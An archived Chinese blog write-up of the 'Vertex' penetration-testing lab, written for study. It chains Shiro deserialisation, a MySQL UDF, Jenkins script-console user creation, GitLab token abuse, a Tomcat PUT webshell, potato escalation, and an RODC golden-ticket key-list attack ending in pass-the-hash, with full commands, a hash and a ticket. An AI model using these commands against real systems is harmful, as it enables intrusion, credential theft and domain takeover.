---
title: 春秋云镜-Vertex
author: fffffilm
blog_name: fffffilm's learning
blog_url: http://fffffilm.top/
source_url: http://fffffilm.top/2025/07/13/%E6%98%A5%E7%A7%8B%E4%BA%91%E9%95%9C-Vertex
published_at: '2025-07-13'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- udf
- 免杀
- shiro
- gitlab
- RODC
summary: enjoy learning
license: 版权归原作者所有
content_hash: sha256:6c4e2ee856a59f7e086cd915f3c43b5f607489d140aae3bbedfb29b2734e7798
---

> **原文标题**：春秋云镜-Vertex
> **作者 / 博客**：fffffilm（[fffffilm's learning](http://fffffilm.top/)）
> **原文链接**：<http://fffffilm.top/2025/07/13/%E6%98%A5%E7%A7%8B%E4%BA%91%E9%95%9C-Vertex>
> **发布日期**：2025-07-13 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

渗透

# Vertex

## flag1（外网8.145.32.4）

给了两个ip，先fscan开扫

```cmd
fscan -h 8.145.32.96

   ___                              _
  / _ \     ___  ___ _ __ __ _  ___| | __
 / /_\/____/ __|/ __| '__/ _` |/ __| |/ /
/ /_\\_____\__ \ (__| | | (_| | (__|   <
\____/     |___/\___|_|  \__,_|\___|_|\_\
                     fscan version: 1.8.3
start infoscan
8.145.32.96:135 open
8.145.32.96:139 open
8.145.32.96:80 open
8.145.32.96:1433 open
8.145.32.96:8172 open
8.145.32.96:8000 open
[*] alive ports len is: 6
start vulscan
[*] NetInfo
[*]8.145.32.96
   [->]WIN-IISSERER
   [->]192.168.8.9
[*] WebTitle http://8.145.32.96        code:200 len:43679  title:VertexSoft
[*] WebTitle https://8.145.32.96:8172  code:404 len:0      title:None
[*] WebTitle http://8.145.32.96:8000   code:200 len:4018   title:Modbus Monitor - VertexSoft Internal Attendance System
已完成 6/6
[*] 扫描结束,耗时: 54.5470201s
```

第二个扫描结果

```cmd
fscan -h 8.145.32.4

   ___                              _
  / _ \     ___  ___ _ __ __ _  ___| | __
 / /_\/____/ __|/ __| '__/ _` |/ __| |/ /
/ /_\\_____\__ \ (__| | | (_| | (__|   <
\____/     |___/\___|_|  \__,_|\___|_|\_\
                     fscan version: 1.8.3
start infoscan
8.145.32.4:22 open
8.145.32.4:8080 open
[*] alive ports len is: 2
start vulscan
[*] WebTitle http://8.145.32.4:8080    code:302 len:0      title:None 跳转url: http://8.145.32.4:8080/login;jsessionid=227B54569F98BD5F85F6DBD98734CDE2
[*] WebTitle http://8.145.32.4:8080/login;jsessionid=227B54569F98BD5F85F6DBD98734CDE2 code:200 len:1383   title:Master ERP login Form
[+] PocScan http://8.145.32.4:8080 poc-yaml-spring-actuator-heapdump-file
[+] PocScan http://8.145.32.4:8080 poc-yaml-springboot-env-unauth spring2
```

访问这个actuator/heapdump拿到heapdump，然后用jddump拿到key打shiro反序列化

![image-20250602140415480](./images/01.webp)

![image-20250603153003763](./images/02.webp)

## flag2（192.168.8.38）

注入内存马失败了，直接写个公钥进去。

扫描内网

```bash
./fscan -h 192.168.8.146/24

   ___                              _
  / _ \     ___  ___ _ __ __ _  ___| | __
 / /_\/____/ __|/ __| '__/ _` |/ __| |/ /
/ /_\\_____\__ \ (__| | | (_| | (__|   <
\____/     |___/\___|_|  \__,_|\___|_|\_\
                     fscan version: 1.8.4
start infoscan
(icmp) Target 192.168.8.146   is alive
(icmp) Target 192.168.8.9     is alive
(icmp) Target 192.168.8.12    is alive
(icmp) Target 192.168.8.16    is alive
(icmp) Target 192.168.8.26    is alive
(icmp) Target 192.168.8.42    is alive
(icmp) Target 192.168.8.38    is alive
(icmp) Target 192.168.8.253   is alive
[*] Icmp alive hosts len is: 8
192.168.8.42:22 open
192.168.8.9:80 open
192.168.8.146:22 open
192.168.8.12:139 open
192.168.8.9:1433 open
192.168.8.38:445 open
192.168.8.16:139 open
192.168.8.9:139 open
192.168.8.26:445 open
192.168.8.16:445 open
192.168.8.38:135 open
192.168.8.12:445 open
192.168.8.26:135 open
192.168.8.16:135 open
192.168.8.9:445 open
192.168.8.26:8080 open
192.168.8.12:135 open
192.168.8.9:135 open
192.168.8.16:8080 open
192.168.8.146:8080 open
192.168.8.9:8000 open
192.168.8.38:139 open
192.168.8.26:139 open
192.168.8.42:80 open
192.168.8.38:3306 open
192.168.8.12:88 open
192.168.8.42:8060 open
192.168.8.9:8172 open
192.168.8.42:9094 open
[*] alive ports len is: 29
start vulscan
[*] NetInfo
[*]192.168.8.26
   [->]WIN-PC3788
   [->]192.168.8.26
[*] NetInfo
[*]192.168.8.38
   [->]WIN-OPS88
   [->]192.168.8.38
[*] NetInfo
[*]192.168.8.9
   [->]WIN-IISSERER
   [->]192.168.8.9
[*] NetBios 192.168.8.16    WORKGROUP\WIN-SERVER03
[*] NetBios 192.168.8.12    [+] DC:VERTEXSOFT\RODC
[*] NetBios 192.168.8.9     WORKGROUP\WIN-IISSERER
[*] NetInfo
[*]192.168.8.16
   [->]WIN-SERVER03
   [->]192.168.8.16
[*] NetInfo
[*]192.168.8.12
   [->]RODC
   [->]192.168.8.12
[*] NetBios 192.168.8.38    WORKGROUP\WIN-OPS88
[*] WebTitle http://192.168.8.146:8080 code:302 len:0      title:None 跳转url: http://192.168.8.146:8080/login;jsessionid=D5979024A0B1D37596E07EE45044C492
[*] WebTitle http://192.168.8.9        code:200 len:43679  title:VertexSoft
[*] WebTitle http://192.168.8.42:8060  code:404 len:555    title:404 Not Found
[*] WebTitle http://192.168.8.146:8080/login;jsessionid=D5979024A0B1D37596E07EE45044C492 code:200 len:1383   title:Master ERP login Form
[*] WebTitle http://192.168.8.9:8000   code:200 len:4018   title:Modbus Monitor - VertexSoft Internal Attendance System
[*] NetBios 192.168.8.26    WORKGROUP\WIN-PC3788
[*] WebTitle https://192.168.8.9:8172  code:404 len:0      title:None
[*] WebTitle http://192.168.8.42       code:302 len:99     title:None 跳转url: http://192.168.8.42/users/sign_in
[*] WebTitle http://192.168.8.26:8080  code:200 len:147    title:第一个 JSP 程序
[*] WebTitle http://192.168.8.42/users/sign_in code:200 len:11166  title:登录 · GitLab
[*] WebTitle http://192.168.8.16:8080  code:403 len:594    title:None
[+] PocScan http://192.168.8.146:8080 poc-yaml-spring-actuator-heapdump-file
[+] PocScan http://192.168.8.146:8080 poc-yaml-springboot-env-unauth spring2
[+] mysql 192.168.8.38:3306:root 123456
```

看看有哪些目标

> 192.168.8.146 外网（已拿下）
> 192.168.8.9 WORKGROUP\WIN-IISSERER 也就是另一个外网了
> 192.168.8.12 DC:VERTEXSOFT\RODC
> 192.168.8.16 WORKGROUP\WIN-SERVER03 有个Jenkins
> 192.168.8.26 WORKGROUP\WIN-PC3788
> 192.168.8.42 一个gitlab
> 192.168.8.38 WORKGROUP\WIN-OPS88 有个mysql
> 192.168.8.253

靶机不出网，只能做正向代理。有个数据库的弱口令直接打udf了。不知道为什么mdut连不上，直接手搓一遍udf了。

![image-20250602142724136](./images/03.png)

![image-20250603152928911](./images/04.webp)

## flag3（192.168.8.16）

再看16的Jenkins，直接默认密码admin/admin123登录成功，然后在manage/script这里执行命令

![image-20250602143704956](./images/05.webp)

加个用户

```groovy
println "net user fffffilm Password@973 /add".execute().text
println "net localgroup administrators fffffilm /add".execute().text
```

![image-20250603153047979](./images/06.webp)

## flag4（192.168.8.42）

然后从C:\ProgramData\Jenkins.jenkins\credentials.xml这里拿到API Token

![image-20250602144446225](./images/07.webp)

`<apiToken>{AQAAABAAAAAgvBTIIfz3QQnmD8y+ncKsVDqTEsdqjxdp/rkK9tRPkckOfP9xBtu6uqckTjQJ6gJj}</apiToken>`

{AQAAABAAAAAgqoi+w8f2N/rXi0qZEha5nGPamO0CIjokzT/a64spCEBqrIv7dFOC/dVxZwp+6CCU}

解密得到

```groovy
println(hudson.util.Secret.decrypt("{AQAAABAAAAAgvBTIIfz3QQnmD8y+ncKsVDqTEsdqjxdp/rkK9tRPkckOfP9xBtu6uqckTjQJ6gJj}"))
```

![image-20250602144609534](./images/08.webp)

使用拿到的明文token来访问gitlab

```bash
curl --header "PRIVATE-TOKEN:[REDACTED_GITLAB_TOKEN]" "http://192.168.8.42/api/v4/projects"
```

不知道为什么报这个了

![image-20250602162513489](./images/09.webp)

过了一个月发现有人解出来了，就又打了一下，发现token变了，重新解一下

```groovy
println(hudson.util.Secret.decrypt("{AQAAABAAAAAgqoi+w8f2N/rXi0qZEha5nGPamO0CIjokzT/a64spCEBqrIv7dFOC/dVxZwp+6CCU}"))
```

拿到了token：`[REDACTED_GITLAB_TOKEN]`

```
curl --header "PRIVATE-TOKEN:[REDACTED_GITLAB_TOKEN]" "http://192.168.8.42/api/v4/projects"
```

现在成功了

![image-20250710174229321](./images/10.webp)

git clone [http://192.168.8.42:[email protected]/vertexsoft/vertexsoftbackup.git](http://192.168.8.42:[REDACTED_GITLAB_TOKEN]@192.168.8.42/vertexsoft/vertexsoftbackup.git)

在vertexsoftbackup.git里面找到flag

![image-20250710174619341](./images/11.webp)

## flag5（外网8.145.32.96）

再把把源码拉下来看看

git clone [http://192.168.8.42:[email protected]/vertexsoft/hexo.git](http://192.168.8.42:[REDACTED_GITLAB_TOKEN]@192.168.8.42/vertexsoft/hexo.git)
git clone [http://192.168.8.42:[email protected]/vertexsoft/vertexapp.git](http://192.168.8.42:[REDACTED_GITLAB_TOKEN]@192.168.8.42/vertexsoft/vertexapp.git)
git clone [http://192.168.8.42:[email protected]/vertexsoft/erp_old.git](http://192.168.8.42:[REDACTED_GITLAB_TOKEN]@192.168.8.42/vertexsoft/erp_old.git)
git clone [http://192.168.8.42:[email protected]/vertexsoft/portalcode.git](http://192.168.8.42:[REDACTED_GITLAB_TOKEN]@192.168.8.42/vertexsoft/portalcode.git)

portalcode就是外网的一些配置和前端代码，但是配置文件里面的sqlserver密码用*替换掉了

![image-20250713145402358](./images/12.webp)

继续看这个外网，有个需要admin才能进入的文件下载。抓这个注册的包，发现role是直接http明文传输的，改成admin即可。

![image-20250602150127893](./images/13.webp)

然后发现有个任意文件读取

![image-20250602150255993](./images/14.webp)

直接读刚刚看不到的mssql密码：sa/Sa1pYbSM!dsQ

![image-20250602150347032](./images/15.webp)

成功连接

![image-20250602150701310](./images/16.webp)

但是权限很低

![image-20250602150738972](./images/17.webp)

上传土豆提权之后发现文件就没了，有杀软。做个免杀再传上去

C:/Users/Public/msSP.exe -a “whoami”

![image-20250603145015472](./images/18.webp)

现在是system权限了。rdp上去读flag

![image-20250603145414840](./images/19.webp)

## flag6（192.168.8.26）

是个tomcat，直接PUT一个马上去

![image-20250602152843028](./images/20.webp)

```http
PUT /backup/upload/film.jsp HTTP/1.1
Host: 192.168.8.26:8080
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9,en;q=0.8,en-GB;q=0.7,en-US;q=0.6
Pragma: no-cache
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Safari/537.36 Edg/137.0.0.0
Cookie: JSESSIONID=6B3D3A23ABA27BAB5D885FFA10D22FBB; JSESSIONID=BB14182DD0348C70007817247DDEEB2E
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Cache-Control: no-cache
Content-Type: application/x-www-form-urlencoded

<%                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                              %><%
%>
```

但是直接访问不会解析，发现还会在backup/目录也生成一个同样的文件，这里的film.jsp可以解析。

然后还是土豆提权。再rdp上去读flag

![image-20250603150236807](./images/21.png)

![image-20250603150508849](./images/22.webp)

## flag7（192.168.8.12）

从mysql主机那里拿到一个xlsx文件

![image-20250602154147585](./images/23.webp)

```bash
netexec smb 192.168.8.12 -u user.txt -p pass.txt -d VERTEXSOFT 2>/dev/null
```

发现这些账号密码都过期了。

![image-20250602154540369](./images/24.webp)

随便选一个账号

```bash
rdesktop 192.168.8.12 -u "vertexsoft.local\IsabellaTech" -p "Nt5w0V4?Ff"
```

rdp上去改密码。

![image-20250603151427936](./images/25.png)

## flag8（DC）

现在登录到了RODC机器，参考[只读域控制器RODC是难打还是不能打？ - FreeBuf网络安全行业门户](https://www.freebuf.com/articles/network/362023.html)

> 攻击思路：如果有修改RODC属性的权限，可以修改两个关键属性，将域管添加到 msDS-RevealOnDemandGroup 属性中，然后抓取RODC的krbtgt_xxxxx账号凭证，伪造域管的金票，随后发起TGS-REQ（包含KERB-KEY-LIST-REQ），这时域控会回给RODC一个KERB-KEY-LIST-REP包，该包内含有域管的凭证

猕猴桃、PowerView.ps1和Rubeus.exe传上去，记得关windows defendens

获取RODC的krbtgt_xxxxx账号凭证

```powershell
PS C:\Users\Administrator\flag> Get-ADComputer RODC -Properties msDS-KrbTgtLink

DistinguishedName : CN=RODC,OU=Domain Controllers,DC=vertexsoft,DC=local
DNSHostName       : RODC.vertexsoft.local
Enabled           : True
msDS-KrbTgtLink   : CN=krbtgt_4156,CN=Users,DC=vertexsoft,DC=local
Name              : RODC
ObjectClass       : computer
ObjectGUID        : e8a6323d-bf5c-438c-b6bd-5eb00b0250fa
SamAccountName    : RODC$
SID               : S-1-5-21-1670446094-1720415002-1380520873-1106
UserPrincipalName :

PS C:\Users\Administrator\flag> Get-ADUser krbtgt_4156 -Properties msDS-SecondaryKrbTgtNumber,msDS-KrbTGTLinkBl

DistinguishedName          : CN=krbtgt_4156,CN=Users,DC=vertexsoft,DC=local
Enabled                    : False
GivenName                  :
msDS-KrbTGTLinkBl          : {CN=RODC,OU=Domain Controllers,DC=vertexsoft,DC=local}
msDS-SecondaryKrbTgtNumber : 4156
Name                       : krbtgt_4156
ObjectClass                : user
ObjectGUID                 : f72de4ed-84c3-4b2d-b6d0-05d55795b8cf
SamAccountName             : krbtgt_4156
SID                        : S-1-5-21-1670446094-1720415002-1380520873-1107
Surname                    :
UserPrincipalName          :
```

猕猴桃抓一下哈希

```powershell
.\mimikatz.exe "Privilege::Debug" "log" "lsadump::lsa /patch" "exit"
```

![image-20250621154918075](./images/26.webp)

再通过 PowerView.ps1 清空 msDS-NeverRevealGroup 属性：

```powershell
cd C:\Users\Administrator\flag
Import-Module .\PowerView.ps1
Set-DomainObject -Identity 'CN=RODC,OU=Domain Controllers,DC=vertexsoft,DC=local' -Clear 'msDS-NeverRevealGroup'
```

然后将域管理员账户添加到msDS-RevealOnDemandGroup 属性中。

```powershell
Set-DomainObject -Identity 'CN=RODC,OU=Domain Controllers,DC=vertexsoft,DC=local' -Set @{'msDS-RevealOnDemandGroup'=@('CN=Administrator,CN=Users,DC=vertexsoft,DC=local')}
```

![image-20250621155250173](./images/27.webp)

然后构造golden ticket

```powershell
.\Rubeus.exe golden /rodcNumber:4156 /rc4:34e335179246ef930dc33fd1e3de6e9e /user:administrator /id:500 /domain:vertexsoft.local /sid:S-1-5-21-1670446094-1720415002-1380520873 /nowrap
```

拿到了

![image-20250621155340385](./images/28.webp)

之后将这个黄金票据用于向域控发送kebtgt服务的TGS-REQ，TGS-REQ包含 **Key List Request(KERB-KEY-LIST-REQ)结构**，该结构用于请求KDC 可以提供给客户端的密钥类型列表。**如果目标账户在RODC的 msDS-RevealOnDemandGroup 属性中且不在 msDS-NeverRevealGroup 属性中，TGS-REP将返回一个包含目标用户凭证的KERB-KEY-LIST-REP结构，解密后可以获得其hash从而进行PTH。**

```powershell
.\Rubeus.exe asktgs /enctype:rc4 /keyList /service:krbtgt/vertexsoft.local /dc:DC.vertexsoft.local /ticket:doIFpjCCBaKgAwIBBaEDAgEWooIElzCCBJNhggSPMIIEi6ADAgEFoRIbEFZFUlRFWFNPRlQuTE9DQUyiJTAjoAMCAQKhHDAaGwZrcmJ0Z3QbEHZlcnRleHNvZnQubG9jYWyjggRHMIIEQ6ADAgEXoQYCBBA8AACiggQyBIIELq6PE6QEVVyVl+82dwuAlQdI3MeT7E2kGkz9D9h0UM2tLd5fGruWL6c+uEmOW9a2eChAroD7/qTWwzQZpIQFWx6hJL1+ebXWho6lBFC9PmG+08ltekfprfQkXgtVtwtXxxp3IQaEi2NHuYgYbCVoeJ/y9oY9AjBpZvj13MiTEWbCLYrCqhSl4kffzvu9kPNYNCU5HrQiBigBAGbYbgYpK5S5eRyCHOS58Qw3FvrTAikbpGg3p61Y4jqSVClufgGU9c9NPaQNpwGeo2ir8qdGW2D4B01cde133Tz0sywZ3HB9aqJxipAUJ0AC1YGnQLz0i6vcyqF1lh/T8RdbaYAw/TWKMk2XXvk02eRrRNLhYadAZUVnKLUgaX9umswCnN94LENgCSMF5A5yS9HVCgtK9YtjinY1qkhb9Zmuyxnr1AnSHl4DXy0hbkzr921vcxMDpudyi9BgAhLUOb9C0YWqflKxfk0DrSdEAINULG2PzPyDCa+/vzha2Kw2Ontl0swJgI6rmBehsAgxpbgYFwg/jPjprKiaXzk75vIY0joFlrUs4ViYhfAtVNVsHwJ3ogkqbwYpASdW+bn15uihLpVg/WIQLQsDcLf0ovPPT1nCi1WZBvlPLHLQqdhrjGxDXBNH1v0iCO0TXZt5d8nrtjhCsdeHsNNwUD+gKVk0ZW1VoIcRMqqXn6dOB1er51vBhaZnCzb8ljW8JWxykHCDwiFBhycKkDwAOJpwt3YSRbkJkd1A5/lhxIhlgPDzt1xKrtu1a3dbVxyH9B66A0ymuJ7IeSmhjWMjpyX1o24ZBmgUzSg+mtkXrgcimm9sGuyN6opRRD8eXc0L08gYE2A/fGK/j/8o/bcx1pNjqsQv9KTc+ZjRSjoEB2Ojh33oW6YlaBQ+kajVnUfOOzt0YDWB6jIi14g3/obBy/Vc+RI2Uv+FsYa8NJichib34NtvyrHbmAaYtZ52AdEZbwc1s4LNgdT6cjm1Niws2eyoaGZ0fveYgGV+G3uxPvDo6lWI85vpbWAYzwls01X3o34pyHL+TDe4/7tqCvDrtuf6TntiDHngTT0hHY7K2j1GG3HSLB2Ts/GRtRK8Vs/sbROXgENabJMeu6UDSZzFs4FmksAubb0b01fI0KnDZjdsgKerOgbG7OZ9FezP05PQk6baro8WPY8vg4ru3x5r0Bv/FITi8CnScPvQzzIb7ZUMuljUmD/qJSMZSNbxOJgGUDGrcILtfygrWzT+Z4GzGjgk75x4aA3jhefCY2z9CoaEzK3+F6UqCOG4Z9lcBxMF+AwR+f7Jb5IZyfLCR3URljFd9qA+G1Wo9g1GW8DjI27u3aShhdHV8l7VShu8u/kvc5vVhj3Agr07aa57SfQWNCbB95lrgXKkiXDAQ3SJw/WvNq4DrElVnA5yHa0oB3vOZ6ZXrd3Sp4c+o4H6MIH3oAMCAQCige8Egex9gekwgeaggeMwgeAwgd2gGzAZoAMCARehEgQQQ2I5E+v7DKaenLms9horhKESGxBWRVJURVhTT0ZULkxPQ0FMohowGKADAgEBoREwDxsNYWRtaW5pc3RyYXRvcqMHAwUAQOAAAKQRGA8yMDI1MDYyMTA3NTI1OFqlERgPMjAyNTA2MjEwNzUyNThaphEYDzIwMjUwNjIxMTc1MjU4WqcRGA8yMDI1MDYyODA3NTI1OFqoEhsQVkVSVEVYU09GVC5MT0NBTKklMCOgAwIBAqEcMBobBmtyYnRndBsQdmVydGV4c29mdC5sb2NhbA==
```

成功获取哈希

![image-20250621155448178](./images/29.webp)

打PTH

```bash
impacket-smbexec -hashes :EBC447441306783742EE3DF769051B75 VERTEXSOFT.LOCAL/[email protected] -codec gbk
```

![image-20250621155854559](./images/30.webp)

## 参考文章

> [春秋云境-Vertex WriteUp By Chu0 | CN-SEC 中文网](https://cn-sec.com/archives/4109593.html)
>
> [Vertex](https://www.yuque.com/baozongwi/wvmnzu/sbcwenaermiqptp4#NDggI)
>
> [春秋云境-Vertex | Y0ng’s Blog](https://www.y0ng.top/2025/05/30/Vertex/#more)
